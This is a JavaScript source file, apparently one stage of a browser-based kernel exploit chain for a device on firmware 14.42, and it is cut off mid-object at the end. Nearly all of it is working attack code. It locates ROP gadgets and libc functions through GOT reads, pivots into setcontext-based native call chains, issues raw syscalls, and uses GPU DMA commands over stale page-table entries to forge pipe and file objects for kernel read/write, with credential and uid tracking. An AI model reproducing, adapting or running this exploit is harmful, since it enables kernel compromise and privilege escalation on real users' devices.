// Kernel read/write primitive for firmware 14.42.
// Reclaims a file-description slot with pipes over stale GPU PTEs and builds
// fake pipe/file objects through setcontext chains.

(function () {
  const GOT_OFFSET = 0x736fde8;
  const TEXT_END = 0x6ae0000;

  function resolve_kernel(module) {
    const in_text = (value) => value >= module && value < module + TEXT_END;

    const in_lib = (value) => value >= 0x800000000 && value < 0x900000000;

    const gadget = (rva) => {
      const address = module + rva;
      if (!in_text(address)) throw new Error('GADGET_RANGE');
      return address;
    };
    const capture_target = gadget(impl.wk_capture);
    const ret_gadget = gadget(impl.wk_ret);
    const ap = module + impl.wk_function_ap;
    const slot2 = module + impl.wk_function_slot2;
    const vs = read_memory(ap, 24, 'ROUNDTRIP_VTABLE24');
    const v0 = read_qword(vs, 0);
    const v1 = read_qword(vs, 8);
    const v2 = read_qword(vs, 16);
    const exact = in_text(v0) && in_text(v1) && v2 === slot2;
    beacon(
      'ROUNDTRIP_GATE',
      `ap=0x${hex64(ap)}|v0=0x${hex64(v0)}|v1=0x${hex64(v1)}|slot2=0x${hex64(v2)}|expect2=0x${hex64(slot2)}|capture=0x${hex64(capture_target)}|pivot=0x${hex64(module + impl.wk_pivot)}|exact=${exact ? 1 : 0}`,
    );
    if (!exact) throw new Error('RETAIL_ROUNDTRIP_SHAPE');

    const gotPage0 = read_memory(module + GOT_OFFSET + 0x0000, 4096, 'GOT_PAGE0');
    const gotPage2 = read_memory(module + GOT_OFFSET + 0x2000, 4096, 'GOT_PAGE2');
    const gotPage3 = read_memory(module + GOT_OFFSET + 0x3000, 4096, 'GOT_PAGE3');

    let LJ_SETJMP_OFF = false ? 0x3dc8 : 0x3e38;
    let LJ_LONGJMP_OFF = false ? 0x27b8 : 0x2828;
    let setjmp_fn = read_qword(gotPage3, LJ_SETJMP_OFF - 0x3000);
    let longjmp_fn = read_qword(gotPage2, LJ_LONGJMP_OFF - 0x2000);
    const errno_ptr = read_qword(gotPage2, 0x2950 - 0x2000);
    const strerror_ptr = read_qword(gotPage2, 0x2970 - 0x2000);

    const memcpy_ptr = 0;
    beacon(
      'MEMCPY-GOT',
      `ptr=0x${hex64(memcpy_ptr)}|inlib=${in_lib(memcpy_ptr) ? 1 : 0}|setjmp=0x${hex64(setjmp_fn)}|diff=0x${hex64(memcpy_ptr - setjmp_fn)}`,
    );
    const lowSlot = (idx) => {
      const off = idx * 8;
      if (off < 0x1000) return read_qword(gotPage0, off);
      if (off >= 0x2000 && off < 0x3000) return read_qword(gotPage2, off - 0x2000);
      if (off >= 0x3000 && off < 0x4000) return read_qword(gotPage3, off - 0x3000);
      return 0;
    };
    const allExternal = [];
    const collectPage = (page, base) => {
      for (let i = 0; i < 512; i++) {
        const value = read_qword(page, i * 8);

        if (in_lib(value) && !(value >= module + 0x4000000 && value < module + 0x7380000)) {
          allExternal.push({ slot: base + i * 8, value });
        }
      }
    };
    collectPage(gotPage0, 0x0000);
    collectPage(gotPage2, 0x2000);
    collectPage(gotPage3, 0x3000);
    allExternal.sort((a, b) => a.value - b.value);

    const pairs = [];
    let lo = 0;
    let truncated = false;
    for (let i = 0; i < allExternal.length; i++) {
      const target = allExternal[i].value + 0x50;
      while (lo < allExternal.length && allExternal[lo].value < target) lo++;
      if (lo >= allExternal.length) break;
      if (allExternal[lo].value === target) {
        if (pairs.length >= 64) {
          truncated = true;
          break;
        }
        pairs.push([allExternal[i], allExternal[lo]]);
      }
    }
    const shaped = pairs.filter(
      (p) => p[0].slot >= 0x3000 && p[0].slot < 0x4000 && p[1].slot >= 0x2000 && p[1].slot < 0x3000,
    );
    const pick = shaped.length ? shaped : pairs;
    beacon(
      'LJ-CANDIDATES',
      `all=${pairs.length}${truncated ? '+trunc' : ''}|shaped=${shaped.length}|` +
        (pick.length
          ? pick
              .slice(0, 12)
              .map((p) => `${p[0].slot.toString(16)}>${p[1].slot.toString(16)}@0x${hex64(p[0].value)}`)
              .join(',')
          : 'none'),
    );
    if (pick.length) {
      LJ_SETJMP_OFF = pick[0][0].slot;
      LJ_LONGJMP_OFF = pick[0][1].slot;
      setjmp_fn =
        read_qword(gotPage3, LJ_SETJMP_OFF - 0x3000) ||
        read_qword(gotPage0, LJ_SETJMP_OFF) ||
        read_qword(gotPage2, LJ_SETJMP_OFF - 0x2000);
      longjmp_fn =
        read_qword(gotPage2, LJ_LONGJMP_OFF - 0x2000) ||
        read_qword(gotPage0, LJ_LONGJMP_OFF) ||
        read_qword(gotPage3, LJ_LONGJMP_OFF - 0x3000);
    }

    const clusterAround = (slotOffset) => {
      const idx = allExternal.findIndex((e) => e.slot === slotOffset);
      if (idx < 0) return [];
      let lo = idx;
      let hi = idx;
      while (lo > 0 && allExternal[lo].value - allExternal[lo - 1].value <= 0x40000) lo--;
      while (hi + 1 < allExternal.length && allExternal[hi + 1].value - allExternal[hi].value <= 0x40000)
        hi++;
      return allExternal.slice(lo, hi + 1);
    };
    const cluster14 = clusterAround(14 * 8);
    const clusterErrno = clusterAround(0x2950);
    const lkEntries = clusterErrno.length ? clusterErrno : cluster14;
    const lk_entry = lkEntries.length ? lkEntries[0].value : 0;
    const lj_delta = longjmp_fn - setjmp_fn;
    beacon(
      'LK-TARGETED',
      `errno=0x${hex64(errno_ptr)}|str=0x${hex64(strerror_ptr)}|c14=${cluster14.length}|cE=${clusterErrno.length}|n=${lkEntries.length}|first=0x${hex64(lk_entry)}|last=0x${hex64(lkEntries.length ? lkEntries[lkEntries.length - 1].value : 0)}|setjmp=0x${hex64(setjmp_fn)}|longjmp=0x${hex64(longjmp_fn)}|delta=0x${hex64(lj_delta)}`,
    );
    beacon(
      'GOT-SLOTS',
      `s12=0x${hex64(lowSlot(12))}|s14=0x${hex64(lowSlot(14))}|s16=0x${hex64(lowSlot(16))}|s20=0x${hex64(lowSlot(20))}|s336=0x${hex64(lowSlot(336))}|s392=0x${hex64(lowSlot(392))}`,
    );
    for (let i = 0; i < lkEntries.length; i += 12) {
      beacon(
        'GOT-CL' + i / 12,
        lkEntries
          .slice(i, i + 12)
          .map((e) => `0x${e.slot.toString(16)}@0x${hex64(e.value)}`)
          .join(','),
      );
    }
    if (!in_lib(setjmp_fn) || !in_lib(longjmp_fn) || lj_delta !== 0x50) throw new Error('LJ_PAIR');
    flush_beacons();
    return {
      syscall_wrapper: lk_entry + 7,
      lkEntries,

      errno_fn: 0,
      notify_fn: 0,
      libc_strerror: strerror_ptr,
      setjmp_fn,
      longjmp_fn,
      capture_target,
      ret: ret_gadget,
      ap,
      ap_slot0: v0,
      pivot_target: gadget(impl.wk_pivot),
      pop_rax: gadget(impl.wk_pop_rax_ret),
      pop_rdi: gadget(impl.wk_pop_rdi_ret),
      pop_rsi: gadget(impl.wk_pop_rsi_ret),
      pop_rdx: gadget(impl.wk_pop_rdx_ret),
      pop_rcx: gadget(impl.wk_pop_rcx_ret),
      pop_r8: gadget(impl.wk_pop_r8_ret),
      pop_r9: gadget(impl.wk_pop_r9_ret),
      store_rax: gadget(impl.wk_store_rax_ret),
      pop_rsp: gadget(impl.wk_pop_rsp_ret),
      memcpy_ptr,
    };
  }

  async function run(env) {
    const stage = env.stage;
    const module = env.module;

    //#region Client graph and context setup
    const targets = resolve_kernel(module);
    const capture_target = targets.capture_target;
    if (stage_set.delete(target) !== true || stage_set.has(target) === true)
      throw new Error('STAGE_TARGET_DETACH');
    target_added = false;
    graph_snapshot = snapshot_carrier();
    const callable = stage.backing + STAGE_K;
    native_context = { module, stage, targets, callable };
    const graph_base = stage.backing + STAGE_GRAPH;
    const cf = arw_handoff.backing;

    const cf_clients = read_memory(cf + 0x58, 16, 'CF_CLIENTS');
    const cf_table_orig = read_qword(cf_clients, 0);
    const cf_op_orig = read_uint32(cf_clients, 8);
    const cf_max_orig = read_uint32(cf_clients, 12);
    if (cf_op_orig > cf_max_orig) throw new Error('CF_CLIENTS_COUNTS');
    const cf_ptr_addr = cf + 0x58;
    const cf_ptr_lo = cf_ptr_addr % 4294967296;
    const cf_ptr_hi = Math.floor(cf_ptr_addr / 4294967296);
    const K1_VT_OFF = 0x4000;

    const graph_ptr = graph_base + 0x3c;

    fr_sync_write_pointer(
      cf_ptr_lo,
      cf_ptr_hi,
      graph_ptr % 4294967296,
      Math.floor(graph_ptr / 4294967296),
      'CF-CLIENTS',
    );
    const counts_addr = cf + 0x60;
    const counts_lo = counts_addr % 4294967296;
    const counts_hi = Math.floor(counts_addr / 4294967296);
    fr_sync_write_pair(counts_lo, counts_hi, cf_op_orig, cf_max_orig, 'CF-COUNTS');
    const wtest_addr = stage.backing + STAGE_GRAPH + 0x100;
    fr_sync_write_pair(
      wtest_addr % 4294967296,
      Math.floor(wtest_addr / 4294967296),
      0x3b,
      0x123,
      'STAGE-WTEST',
    );
    beacon(
      'STAGE-WTEST',
      `addr=0x${hex64(wtest_addr)}|from=0x${hex32(stage_view.getUint32(STAGE_GRAPH + 0x100, true))}|to=0x${hex32(stage_view.getUint32(STAGE_GRAPH + 0x104, true))}`,
    );
    fr_cache.clear();
    const clients_check = read_memory(cf + 0x58, 16, 'CF_CLIENTS_VERIFY');
    const wired_table = read_qword(clients_check, 0);
    beacon(
      'GRAPH-WIRED',
      `cf=0x${hex64(cf)}|graph=0x${hex64(graph_base)}|table=0x${hex64(wired_table)}|expect=0x${hex64(graph_ptr)}|origTable=0x${hex64(cf_table_orig)}|op=0x${hex32(read_uint32(clients_check, 8))}|max=0x${hex32(read_uint32(clients_check, 12))}|origOp=0x${hex32(cf_op_orig)}|origMax=0x${hex32(cf_max_orig)}`,
    );
    flush_beacons();
    if (wired_table !== graph_ptr) {
      const sptr_addr = stage.backing + STAGE_GRAPH + 0x108;
      fr_sync_write_pointer(
        sptr_addr % 4294967296,
        Math.floor(sptr_addr / 4294967296),
        graph_ptr % 4294967296,
        Math.floor(graph_ptr / 4294967296),
        'STAGE-WPTR',
      );
      const sptr_seen =
        stage_view.getUint32(STAGE_GRAPH + 0x108, true) +
        stage_view.getUint32(STAGE_GRAPH + 0x10c, true) * 4294967296;
      beacon('STAGE-WPTR', `addr=0x${hex64(sptr_addr)}|v=0x${hex64(sptr_seen)}|exp=0x${hex64(graph_ptr)}`);
      fr_sync_write_pair(cf_ptr_lo, cf_ptr_hi, 0x1234, 0x5678, 'CF-WTEST');
      fr_cache.clear();
      const cfw = read_memory(cf + 0x58, 8, 'CF_WTEST_VERIFY');
      beacon('CF-WTEST', `q=0x${hex64(read_qword(cfw, 0))}`);
      throw new Error('GRAPH_WIRING');
    }
    restore_cf_clients = () => {
      fr_sync_write_pointer(
        cf_ptr_lo,
        cf_ptr_hi,
        cf_table_orig % 4294967296,
        Math.floor(cf_table_orig / 4294967296),
        'CF-RESTORE',
      );
      fr_sync_write_pair(counts_lo, counts_hi, cf_op_orig, cf_max_orig, 'CF-RESTORE-COUNTS');
    };
    if (fr_real_selector && fr_real_selector.hi) {
      const real_sel = fr_ptr(fr_real_selector.lo, fr_real_selector.hi);
      const rs = read_memory(real_sel + 0x50, 0x80, 'REAL_SEL');
      beacon(
        'REAL-SEL',
        `sel=0x${hex64(real_sel)}|clients=0x${hex64(read_qword(rs, 0x18))}|wImpl=0x${hex64(read_qword(rs, 0x40))}|cb=0x${hex64(read_qword(rs, 0x48))}|id=0x${hex32(read_uint32(rs, 0x50))}|ver=0x${hex32(read_uint32(rs, 0x54))}|b=${rs[0x5c]},${rs[0x5d]},${rs[0x5e]}`,
      );
    }
    const JMPBUF_ORIG = 0x3000;

    const JMPBUF_SIZE = 0xc8;
    const readStageQword = (off) =>
      stage_view.getUint32(off, true) + stage_view.getUint32(off + 4, true) * 4294967296;
    const armGraph = () => {
      arw_handoff.properties_context.setLineDash(FAKE_PROPERTIES);
      configure_map_face(arw_handoff.packed_properties);

      target.family = arw_handoff.family_name;

      pack_callback_graph_stage(STAGE_GRAPH, graph_base, arw_handoff.packed_properties, module, callable);
      stage_write64(stage_view, STAGE_K, targets.ap);
    };
    let k1Count = 0;
    let k1ZeroObs = false;
    const triggerK1 = (bufAddr, fnAddr) => {
      k1Count++;
      if (!skipPackOnce) {
        pack_callback_graph_stage(STAGE_GRAPH, graph_base, arw_handoff.packed_properties, module, callable);

        stage_write64(stage_view, STAGE_GRAPH + 0x20, graph_base + 0x80);

        stage_write64(stage_view, STAGE_GRAPH + 0xa8, graph_base + 0xc0);

        if (k1ClonePtr) {
          stage_write64(stage_view, STAGE_GRAPH + 0xb0, k1ClonePtr);
        } else if (k1RealWrapper && typeof fr_wrapper !== 'undefined' && fr_wrapper && fr_wrapper.lo) {
          stage_write64(stage_view, STAGE_GRAPH + 0xb0, fr_ptr(fr_wrapper.lo, fr_wrapper.hi));
        } else {
          for (let i2 = 0; i2 < 128; i2++) stage_write64(stage_view, K1_VT_OFF + i2 * 8, module + 0x4009c20);
          stage_write64(stage_view, 0x3400, stage.backing + K1_VT_OFF);
          stage_write64(stage_view, STAGE_GRAPH + 0xb0, stage.backing + 0x3400);
        }
        stage_write64(stage_view, STAGE_GRAPH + 0xc0, 0x100);
        stage_write64(stage_view, STAGE_GRAPH + 0xc8, graph_base + 0xa8);

        if (k1ZeroObs) stage_write32(stage_view, STAGE_GRAPH + 0x9c, 0);

        stage_write64(stage_view, STAGE_K, targets.ap);
        stage_write64(stage_view, STAGE_K + 8, bufAddr);
        stage_write64(stage_view, STAGE_K + 16, fnAddr);
      } else {
        skipPackOnce = false;
      }
      target.sizeAdjust = next_size_adjust();
    };

    let skipPackOnce = false;
    let k1RealWrapper = false;
    let k1ClonePtr = 0;

    for (let i = 0; i < JMPBUF_SIZE; i++) stage_raw[JMPBUF_ORIG + i] = 0;
    armGraph();

    try {
      const tbl = module + 0x7162570;
      const thunk = module + 0x47f7d70;
      const sjAddr = read_qword(read_memory(module + 0x7373850, 8, 'V86_GOTSJ'), 0);
      const ljAddr = read_qword(read_memory(module + 0x7373828, 8, 'V86_GOTLJ'), 0);
      const wOff = 0x5e00;
      const W = stage.backing + wOff;
      beacon(
        'V86-GOT',
        `tbl=0x${hex64(tbl)}|thunk=0x${hex64(thunk)}|sj=0x${hex64(sjAddr)}|lj=0x${hex64(ljAddr)}|delta=0x${hex64(ljAddr - sjAddr)}|sjhi=0x${hex32(Math.floor(sjAddr / 4294967296))}`,
      );
      flush_beacons();
      if (!sjAddr || !ljAddr || ljAddr - sjAddr !== 0x50) throw new Error('V86_SLOTS');
      stage_write64(stage_view, wOff, tbl);
      stage_write64(stage_view, wOff + 8, stage.backing + JMPBUF_ORIG);
      stage_write64(stage_view, wOff + 16, sjAddr);

      for (let i = 0; i < JMPBUF_SIZE; i++) stage_raw[JMPBUF_ORIG + i] = 0;
      k1ClonePtr = W;
      k1ZeroObs = false;

      const stL = ['sj', 'lj', 'k10'];

      let runner = null;
      let ctxSetcontext = 0,
        ctxG1 = 0,
        ctxTimeAddr = 0,
        ctxTramp = 0,
        ctxTimeVal = 0;
      let ctxLkb = 0,
        ctxGapAddr = 0,
        ctxMemcpyAddr = 0,
        ctxMemsetAddr = 0;

      let s2PipeFds = [],
        s2PreOpenSet = new Set(),
        s2NewFdList = [],
        s2NewFdModes = [],
        s2OpenFd = -1,
        s2Ok = true,
        s2MapOk = false;

      for (let ti = 0; ti < 8; ti++) {
        stage_raw[0x9000 + ti] = [0xd4, 0xc3, 0xb2, 0xa1, 0x88, 0x77, 0x66, 0x55][ti];
      }
      stage_write64(stage_view, 0xda80, 0);
      stage_write64(stage_view, 0xda88, 50000000);
      const s5PtCount = 48,
        s5PtBase0 = 0x680000000;

      for (let k = 0; k < s5PtCount * 2; k++) {
        const reg = Math.floor(k / 2),
          base = k & 1 ? 0xbb00000000000000n : 0xaa00000000000000n;
        stage_view.setBigUint64(0x8c00 + k * 8, base | BigInt(reg), true);
      }

      let s8ScanChunks = [],
        s8ChunkSet = new Set(),
        s8ChunkIdx = 0,
        s8ScanDoneCount = 0,
        s8OkChunks = 0,
        s8PopRdiCount = 0;

      const gp = module + 0x7372000;
      const gb = read_memory(gp, 0x1000, 'SETCTX_GOT_PAGE');
      const lkb = read_qword(gb, 0x3c0) - 0xf890;
      const getpidAddr = read_qword(gb, 0x3c8);
      const closeAddr = read_qword(gb, 0x3b8);
      const mprotAddr = read_qword(gb, 0xe40);
      const clkAddr = read_qword(gb, 0xdf0);
      ctxTimeAddr = clkAddr;
      const okBase =
        lkb > 0x800000000 &&
        lkb % 0x4000 === 0 &&
        getpidAddr === lkb + 0x1ba50 &&
        closeAddr === lkb + 0x27650 &&
        mprotAddr === lkb + 0x1cb80 &&
        clkAddr === lkb + 0x1b1d0;
      ctxSetcontext = lkb + 0x1c9c0;
      ctxG1 = sjAddr + 0x1b;
      ctxTramp = mprotAddr + 7;
      ctxLkb = lkb;

      const lcb3 = sjAddr - 0x5de20;
      ctxMemcpyAddr = lcb3 + 0x3e80;
      ctxMemsetAddr = lcb3 + 0x14850;
      const gcPath = '/dev/gc';
      for (let i = 0; i < gcPath.length; i++) stage_raw[0xda00 + i] = gcPath.charCodeAt(i);
      stage_raw[0xda00 + gcPath.length] = 0;
      beacon(
        'S6-LIB',
        `lkb=0x${hex64(lkb)}|lcb=0x${hex64(lcb3)}|sc=0x${hex64(ctxSetcontext)}|memcpy=0x${hex64(ctxMemcpyAddr)}`,
      );
      flush_beacons();

      beacon(
        'SETCTX-LKB',
        `lkb=0x${hex64(lkb)}|ok=${okBase ? 1 : 0}|sc=0x${hex64(ctxSetcontext)}|mp=0x${hex64(mprotAddr)}|time=0x${hex64(ctxTimeAddr)}|tramp=0x${hex64(ctxTramp)}`,
      );
      flush_beacons();
      if (!okBase) {
        k1ClonePtr = 0;
        verdict('SETCTX_LKB_MISMATCH', 'fail');
        return;
      }

      //#region Native chain builders
      const U_CALL_OFF = 0x8000;
      const U_JS_OFF = 0x8600;
      const CH_OFF = 0xa000;
      const writeUBase = (baseOff) => {
        for (let i = 0; i < 0x500; i++) stage_raw[baseOff + i] = 0;
        stage_view.setUint8(baseOff + 0xd4, 0x3b);
        stage_view.setUint8(baseOff + 0xd5, 0);
        stage_view.setUint8(baseOff + 0xd6, 0x3b);
        stage_view.setUint8(baseOff + 0xd7, 0);
        stage_write64(stage_view, baseOff + 0xe8, 0x43);
        stage_write64(stage_view, baseOff + 0xf0, 0x202);
        stage_write64(stage_view, baseOff + 0x100, 0x3b);
        stage_write64(stage_view, baseOff + 0x108, 0x480);
        stage_write64(stage_view, baseOff + 0x110, 0x10000);
        stage_write64(stage_view, baseOff + 0x118, 0x20001);
      };
      const buildChainTail = () => {
        writeUBase(U_JS_OFF);
        const jbRbx = readStageQword(JMPBUF_ORIG + 0x08);
        const jbRbp = readStageQword(JMPBUF_ORIG + 0x18);
        stage_write64(stage_view, U_JS_OFF + 0x80, jbRbx);
        stage_write64(stage_view, U_JS_OFF + 0x88, jbRbp);
        stage_write64(stage_view, U_JS_OFF + 0xa0, readStageQword(JMPBUF_ORIG + 0x20));
        stage_write64(stage_view, U_JS_OFF + 0xa8, readStageQword(JMPBUF_ORIG + 0x28));
        stage_write64(stage_view, U_JS_OFF + 0xb0, readStageQword(JMPBUF_ORIG + 0x30));
        stage_write64(stage_view, U_JS_OFF + 0xb8, readStageQword(JMPBUF_ORIG + 0x38));
        stage_write64(stage_view, U_JS_OFF + 0xe0, readStageQword(JMPBUF_ORIG));
        stage_write64(stage_view, U_JS_OFF + 0xf8, readStageQword(JMPBUF_ORIG + 0x10) + 8);

        stage_write64(stage_view, CH_OFF + 0x00, ctxG1);
        stage_write64(stage_view, CH_OFF + 0x08, stage.backing + U_JS_OFF);
        stage_write64(stage_view, CH_OFF + 0x10, ctxSetcontext);
      };
      const prepAlignedCall = () => {
        writeUBase(U_CALL_OFF);
        buildChainTail();

        stage_write64(stage_view, CH_OFF + 0x08, ctxG1);
        stage_write64(stage_view, CH_OFF + 0x10, stage.backing + U_JS_OFF);
        stage_write64(stage_view, CH_OFF + 0x18, ctxSetcontext);
        stage_write64(stage_view, U_CALL_OFF + 0xf8, stage.backing + CH_OFF + 8);
      };

      const s2SetFn = (fnAddr, a0, a1, a2) => {
        prepAlignedCall();
        stage_write64(stage_view, U_CALL_OFF + 0x48, a0 === undefined ? 0 : a0);
        stage_write64(stage_view, U_CALL_OFF + 0x50, a1 === undefined ? 0 : a1);
        stage_write64(stage_view, U_CALL_OFF + 0x58, a2 === undefined ? 0 : a2);
        stage_write64(stage_view, U_CALL_OFF + 0xe0, fnAddr);
      };
      const S2_FSTAT_BUFS = 0x10000;
      const S2_BATCH_U = 0x16000;
      const s2FstatOff = (fd) => S2_FSTAT_BUFS + (fd - 3) * 0x100;
      const s2FstatIsOpen = (fd) => {
        const stOff = s2FstatOff(fd);
        for (let b = 0; b < 0x60; b++) if (stage_raw[stOff + b] !== 0xaa) return true;
        return false;
      };
      const s2BuildFstatBatch = (fdStart, nFds) => {
        buildChainTail();
        for (let k = 0; k < nFds; k++) {
          const fd = fdStart + k;
          const uOff = S2_BATCH_U + k * 0x600;
          const chOff = uOff + 0x500;
          const stOff = s2FstatOff(fd);
          for (let b = 0; b < 0x100; b++) stage_raw[stOff + b] = 0xaa;
          writeUBase(uOff);
          stage_write64(stage_view, uOff + 0x48, fd);
          stage_write64(stage_view, uOff + 0x50, stage.backing + stOff);
          stage_write64(stage_view, uOff + 0x58, 0);
          stage_write64(stage_view, uOff + 0x60, 0);
          stage_write64(stage_view, uOff + 0x90, 0);
          stage_write64(stage_view, uOff + 0x78, 189);
          stage_write64(stage_view, uOff + 0xe0, ctxTramp);
          stage_write64(stage_view, uOff + 0xf8, stage.backing + chOff + 8);
          stage_write64(stage_view, chOff + 8, ctxG1);
          stage_write64(
            stage_view,
            chOff + 0x10,
            k + 1 < nFds ? stage.backing + (S2_BATCH_U + (k + 1) * 0x600) : stage.backing + U_JS_OFF,
          );
          stage_write64(stage_view, chOff + 0x18, ctxSetcontext);
        }
        return stage.backing + S2_BATCH_U;
      };
      const buildNativeChain = (ops) => {
        const n = ops.length;
        if (!n || n > 24) return 0;
        buildChainTail();
        for (let k = 0; k < n; k++) {
          const o = ops[k];
          const a = o.args || [];
          const uOff = S2_BATCH_U + k * 0x600;
          const chOff = uOff + 0x500;
          writeUBase(uOff);
          stage_write64(stage_view, uOff + 0x48, a[0] !== undefined ? a[0] : 0);
          stage_write64(stage_view, uOff + 0x50, a[1] !== undefined ? a[1] : 0);
          stage_write64(stage_view, uOff + 0x58, a[2] !== undefined ? a[2] : 0);
          stage_write64(stage_view, uOff + 0x60, a[3] !== undefined ? a[3] : 0);
          stage_write64(stage_view, uOff + 0x90, a[3] !== undefined ? a[3] : 0);
          stage_write64(stage_view, uOff + 0x68, a[4] !== undefined ? a[4] : 0);
          stage_write64(stage_view, uOff + 0x70, a[5] !== undefined ? a[5] : 0);
          stage_write64(stage_view, uOff + 0x78, o.fn ? 0 : o.sysno || 0);
          stage_write64(stage_view, uOff + 0xe0, o.fn ? o.fn : ctxTramp);
          stage_write64(stage_view, uOff + 0xf8, stage.backing + chOff + 8);
          stage_write64(stage_view, chOff + 8, ctxG1);
          stage_write64(
            stage_view,
            chOff + 0x10,
            k + 1 < n ? stage.backing + (S2_BATCH_U + (k + 1) * 0x600) : stage.backing + U_JS_OFF,
          );
          stage_write64(stage_view, chOff + 0x18, ctxSetcontext);
        }
        return stage.backing + S2_BATCH_U;
      };

      const u32at = (o) => stage_view.getUint32(o, true);
      const q64at = (o) => stage_view.getBigUint64(o, true);
      const putQ = (o, v) => stage_write64(stage_view, o, BigInt(v));
      const putU32 = (o, v) => stage_view.setUint32(o, v >>> 0, true);
      let tasks = [],
        task_index = 0;
      let start_ms = Date.now();
      let time_aborted = false;
      let scratch_addr = 0x250000000,
        scratch_ok = false,
        sig_ok = false,
        timer_armed = false;
      let cmd_shm_fd = -1,
        victim_fd = -1,
        gc_fd = -1;
      let cmd_va = 0x210000000,
        victim_va = 0x310000000;
      let cmd_map_ok = false,
        victim_map_ok = false;
      let scan_entries = [];
      let hit_fd = -1,
        hit_val = 0,
        active_entry_va = 0,
        active_sample_q0 = 0n;
      let pipe_rfd = -1,
        pipe_wfd = -1,
        pipe_target_fd = -1;
      let pipe_fp = 0n,
        pipe_ops = 0n,
        pipe_data = 0n,
        pipe_cred = 0n,
        pipe_buf = 0n,
        pipe_pair = 0n;
      let pipe_write_count = 0,
        rpipe_ptr = 0n;
      let s4SlotB = 0n,
        s4SlotC = 0n,
        s4SlotCOrig = 0n;
      let kr_read_ok = false,
        kr_write_ok = false,
        cred_check_ok = false;
      let uid_after = -1,
        ucred_uid = -1;
      let read_test_q = 0n,
        write_test_got = 0n;
      let last_read_rv = -999,
        last_write_rv = -999;
      let dirty_slots = [];
      let shm_q0 = 0n;
      let leak_cap_ok = true,
        leak1_retry = 0;
      const krw_log = [];
      const note = (s) => {
        krw_log.push(s);
        beacon('K10-NOTE', s);
      };
      const krw_dec = (r) => {
        r = r >>> 0;
        return ((r & 0x40000) !== 0 ? r : (r + 1) >>> 0) >>> 0;
      };
      const krw_decptrlow = (r) => {
        r = r >>> 0;
        let w = krw_dec(r);
        if ((r & 0x40000) !== 0 && (r & 0x3ffff) === 0x3ffff) w = (r + 1) >>> 0;
        return w >>> 0;
      };
      const krw_dechigh3 = (r, p3) => {
        r = r >>> 0;
        if ((r & 0x40000) !== 0 && (r & 0x3ffff) === 0x3ffff) {
          return ((r & 0xff) === p3 ? r : (r + 1) >>> 0) >>> 0;
        }
        return krw_dec(r);
      };
      const joinPtr = (lo, h3) => (0xffn << 56n) | (BigInt((h3 >>> 8) & 0xffffff) << 32n) | BigInt(lo >>> 0);
      const isKptr = (p) => p >> 48n === 0xffffn && (p & 7n) === 0n;
      const batchTask = (ops, opts = {}) => ({
        t: 'batch',
        ops,
        pre: opts.pre || null,
        post: opts.post || null,
      });
      const jsTask = (fn) => ({ t: 'js', fn });
      const sysTask = (sysno, args, onDone, preRun, single = true, minF = 2) => ({
        t: 'sys',
        sysno,
        args: args || [],
        sub: 'clear',
        tries: 0,
        accVals: [],
        result: 0n,
        ok: false,
        onDone: onDone || null,
        preRun: preRun || null,
        single,
        minF,
      });
      const safeNoop = () => ({
        wArg: (s2SetFn(ctxMemsetAddr, stage.backing + 0xdbf0, 0, 8), stage.backing + U_CALL_OFF),
        wFn: ctxSetcontext,
      });
      const s10GpuMultiOps = (items, len) => {
        const cv = cmd_va;
        const img = 0x10000;
        for (let i = 0; i < 0x1800; i++) stage_raw[img + i] = 0;
        for (let k = 0; k < items.length; k++) {
          const co = k * 0x40,
            io = 0x1000 + k * 0x20,
            so = 0x1400 + k * 0x20;
          const cmdVa = cv + co,
            src = items[k].src,
            dst = items[k].dst;
          putU32(img + co + 0x00, 0xc0055000);
          putU32(img + co + 0x04, 0x8c00c000);
          putU32(img + co + 0x08, src % 4294967296);
          putU32(img + co + 0x0c, Math.floor(src / 4294967296));
          putU32(img + co + 0x10, dst % 4294967296);
          putU32(img + co + 0x14, Math.floor(dst / 4294967296));
          putU32(img + co + 0x18, len);
          putU32(img + io + 0x00, 0xc0023f00);
          putU32(img + io + 0x04, cmdVa % 4294967296);
          putU32(img + io + 0x08, Math.floor(cmdVa / 4294967296));
          putU32(img + io + 0x0c, 7);
          putU32(img + so + 0x00, 0);
          putU32(img + so + 0x04, 1);
          putU32(img + so + 0x08, (cv + io) % 4294967296);
          putU32(img + so + 0x0c, Math.floor((cv + io) / 4294967296));
        }
        const ops = [];
        if (cmd_map_ok) ops.push({ fn: ctxMemcpyAddr, args: [cv, stage.backing + img, 0x1800] });
        for (let k = 0; k < items.length; k++) {
          if (cmd_map_ok && gc_fd > 0)
            ops.push({ sysno: 54, args: [gc_fd, 0xc0108102, cv + 0x1400 + k * 0x20, 0, 0, 0] });
        }
        ops.push({ sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] });
        return ops;
      };
      const makeGpuWriteManyTask = (pairs) => {
        const t = batchTask([], {});
        t.pre = () => {
          const cv = cmd_va;
          const items = [];
          const ops = [];
          for (let j = 0; j < pairs.length; j++) {
            putQ(0x15800 + j * 8, pairs[j].valBig);
            ops.push({
              fn: ctxMemcpyAddr,
              args: [cv + 0x2000 + j * 0x40, stage.backing + 0x15800 + j * 8, 8],
            });
            items.push({ src: cv + 0x2000 + j * 0x40, dst: Number(pairs[j].dstVa) });
          }
          const m = s10GpuMultiOps(items, 8);
          for (const o of m) ops.push(o);
          t.ops = ops;
        };
        return t;
      };
      const makeTimerTask = (usec) =>
        batchTask([{ sysno: 83, args: [0, stage.backing + 0xd600, 0, 0, 0, 0] }], {
          pre: () => {
            for (let i = 0; i < 0x20; i++) stage_raw[0xd600 + i] = 0;
            if (usec > 0) {
              putQ(0xd600, 0);
              putQ(0xd608, usec);
              putQ(0xd610, 0);
              putQ(0xd618, usec);
            }
          },
        });
      const makeDisarmTask = () => makeTimerTask(0);
      const makeReportTask = (verdictLabel) =>
        jsTask(() => {
          const report = {
            verdictLabel,
            krw_log: krw_log,
            scrOk: scratch_ok,
            sigOk: sig_ok,
            timerArmed: timer_armed,
            shmFd: cmd_shm_fd,
            vFd: victim_fd,
            gcFd: gc_fd,
            mapOk: cmd_map_ok,
            vMapOk: victim_map_ok,
            scanFoundCount: scan_entries.length,
            scanSample: scan_entries
              .slice(0, 6)
              .map((e) => ({ co: e.co, sampleOff: e.sampleOff, q0: '0x' + e.q0.toString(16) })),
            hitFd: hit_fd,
            hitVal: hit_val,
            activeEntryVa: active_entry_va ? '0x' + active_entry_va.toString(16) : '0',
            pipeTargetFd: pipe_target_fd,
            pipeRfd: pipe_rfd,
            pipeWfd: pipe_wfd,
            pipeFp: '0x' + pipe_fp.toString(16),
            pipeOps: '0x' + pipe_ops.toString(16),
            pipeData: '0x' + pipe_data.toString(16),
